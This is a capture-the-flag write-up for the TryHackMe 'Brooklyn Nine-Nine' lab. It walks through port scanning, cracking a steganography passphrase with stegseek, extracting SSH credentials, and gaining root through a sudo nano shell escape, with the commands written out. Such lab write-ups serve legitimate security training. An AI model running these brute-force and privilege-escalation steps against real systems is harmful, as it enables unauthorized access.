# TryHackMe — Brooklyn Nine-Nine Writeup

## Room Overview

**Brooklyn Nine-Nine** is an easy boot-to-root room themed around the TV show. You start with web enumeration, find a steganography challenge, extract credentials, SSH in as `holt`, and escalate to root via a `sudo` misconfiguration.

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sCV 10.114.150.20
```

Typical findings for this room:
- **Port 80/tcp** — HTTP (web server)
- **Port 21/tcp** — FTP (anonymous login allowed)
- **Port 22/tcp** — SSH (used later for `holt`)

### Web Enumeration

Browsing to `http://10.114.150.20` reveals a page referencing the show. Enumerating the site reveals a downloadable image:

```bash
wget http://10.114.150.20/brooklyn99.jpg
```

Also check `robots.txt` and common directories with `gobuster`/`feroxbuster` if needed.

---

## Steganography

The image `brooklyn99.jpg` likely contains hidden data. Check with `steghide info`:

```bash
steghide info brooklyn99.jpg
```

To brute-force the passphrase quickly, use **stegseek** with `rockyou.txt`:

```bash
stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt
```

Output:

```
[i] Found passphrase: "admin"
[i] Original filename: "note.txt".
[i] Extracting to "brooklyn99.jpg.out".
```

Read the extracted note:

```bash
cat brooklyn99.jpg.out
```

```
Holts Password:
fluffydog12@ninenine

Enjoy!!
```

Manual extraction alternative (if you already know the password):

```bash
steghide extract -sf brooklyn99.jpg -p "admin"
```

---

## Initial Access

Use the extracted credentials to SSH into the target:

```bash
ssh holt@10.114.150.20
```

Password: `fluffydog12@ninenine`

Grab the user flag:

```bash
ls
cat user.txt
```

---

## Privilege Escalation

Check sudo permissions:

```bash
sudo -l
```

The output shows `holt` can run `nano` as root without a password:

```
User holt may run the following commands on ...:
    (ALL) NOPASSWD: /usr/bin/nano
```

Exploit the **nano shell escape** (via GTFOBins):

```bash
sudo nano
```

Inside nano:
1. Press **Ctrl+R** (Read File)
2. Press **Ctrl+X** (Execute Command)
3. Enter:

```
reset; sh 1>&0 2>&0
```

Press Enter — you now have a root shell.

Verify and read the root flag:

```bash
id
cat /root/root.txt
```

---

## Summary

| Phase | Action |
|-------|--------|
| Recon | Nmap → HTTP on 80, FTP on 21, SSH on 22 |
| Enumeration | Found `brooklyn99.jpg` on web server |
| Steganography | `stegseek` brute-forced passphrase `admin`, extracted `note.txt` |
| Credentials | `holt:fluffydog12@ninenine` |
| Initial Access | SSH as `holt`, read `user.txt` |
| Privesc | `sudo -l` → `NOPASSWD: /usr/bin/nano` → GTFOBins shell escape |
| Root | `cat /root/root.txt` |
<img width="866" height="597" alt="image" src="https://github.com/user-attachments/assets/65f68333-7f2d-4e5f-9993-2dd87b796a12" />

---

## Key Takeaways

- **Always check images for steganography.** `stegseek` + `rockyou.txt` is the fastest way to crack a steghide passphrase.
- **Extracted notes often contain credentials** — treat every hidden file as a potential credential leak.
- **`sudo -l` is the first privesc check.** Any GTFOBins-listed binary runnable as root is a shell.
- **Nano's `Ctrl+R` / `Ctrl+X`** is a classic interactive shell escape when `nano` is a sudo-allowed binary.

---

## References

- [Stegseek](https://github.com/RickdeJager/stegseek)
- [GTFOBins — nano](https://gtfobins.github.io/gtfobins/nano/)
- [GTFOBins — less / vim](https://gtfobins.github.io/)
